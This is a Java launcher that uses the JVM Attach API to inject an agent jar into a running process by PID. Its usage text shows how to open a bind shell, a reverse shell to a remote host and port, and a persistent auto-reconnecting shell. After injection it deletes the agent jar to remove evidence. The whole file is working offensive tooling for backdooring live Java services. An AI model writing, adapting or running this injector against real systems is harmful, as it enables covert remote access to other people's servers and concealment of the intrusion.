import com.sun.tools.attach.VirtualMachine;
import java.io.File;

public class Attach {
    public static void main(String[] args) throws Exception {
        if (args.length < 2) {
            System.out.println("用法: Attach <PID> <agent.jar> [选项]");
            System.out.println("");
            System.out.println("选项:");
            System.out.println("  port=PORT          bind shell 端口 (默认 39051)");
            System.out.println("  reverse.host=HOST  反弹目标 IP/域名");
            System.out.println("  reverse.port=PORT  反弹目标端口");
            System.out.println("  reverse.daemon=1   守护重连模式");
            System.out.println("");
            System.out.println("示例:");
            System.out.println("  # 仅 bind shell");
            System.out.println("  Attach 12345 agent.jar");
            System.out.println("");
            System.out.println("  # 仅反弹 shell");
            System.out.println("  Attach 12345 agent.jar reverse.host=10.0.0.1,reverse.port=4444");
            System.out.println("");
            System.out.println("  # bind + 反弹 + 守护重连");
            System.out.println("  Attach 12345 agent.jar port=39051,reverse.host=10.0.0.1,reverse.port=4444,reverse.daemon=1");
            System.exit(1);
        }

        String pid = args[0];
        String jarPath = new File(args[1]).getAbsolutePath();
        String port = "39051";
        String agentArgs = "";

        if (args.length > 2) {
            agentArgs = args[2];
            for (String pair : agentArgs.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv.length == 2 && kv[0].trim().equals("port")) {
                    port = kv[1].trim();
                }
            }
        }

        if (agentArgs.isEmpty()) {
            agentArgs = "agent.port=" + port;
        } else {
            agentArgs = "agent.port=" + port + "," + agentArgs;
        }
        agentArgs += ",agent.jar.path=" + jarPath;

        System.out.println("[*] Target PID:  " + pid);
        System.out.println("[*] Agent JAR:   " + jarPath);
        System.out.println("[*] Bind Port:   " + port);

        if (agentArgs.contains("reverse.host")) {
            String rHost = "", rPort = "";
            for (String pair : agentArgs.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv[0].trim().equals("reverse.host")) rHost = kv[1].trim();
                if (kv[0].trim().equals("reverse.port")) rPort = kv[1].trim();
            }
            System.out.println("[*] Reverse:     " + rHost + ":" + rPort);
        }

        System.out.println("[*] Attaching...");
        VirtualMachine vm = VirtualMachine.attach(pid);
        vm.loadAgent(jarPath, agentArgs);
        vm.detach();

        System.out.println("[+] Agent injected successfully.");

        try {
            File f = new File(jarPath);
            if (f.delete()) {
                System.out.println("[+] Jar deleted.");
            }
        } catch (Throwable t) {}

        System.out.println("");
        if (agentArgs.contains("reverse.host")) {
            System.out.println("[+] 反弹 shell 已启动，请确认监听端已就绪");
        }
        System.out.println("[+] Bind shell 测试: python3 client.py 127.0.0.1 " + port + " \"id\"");
    }
}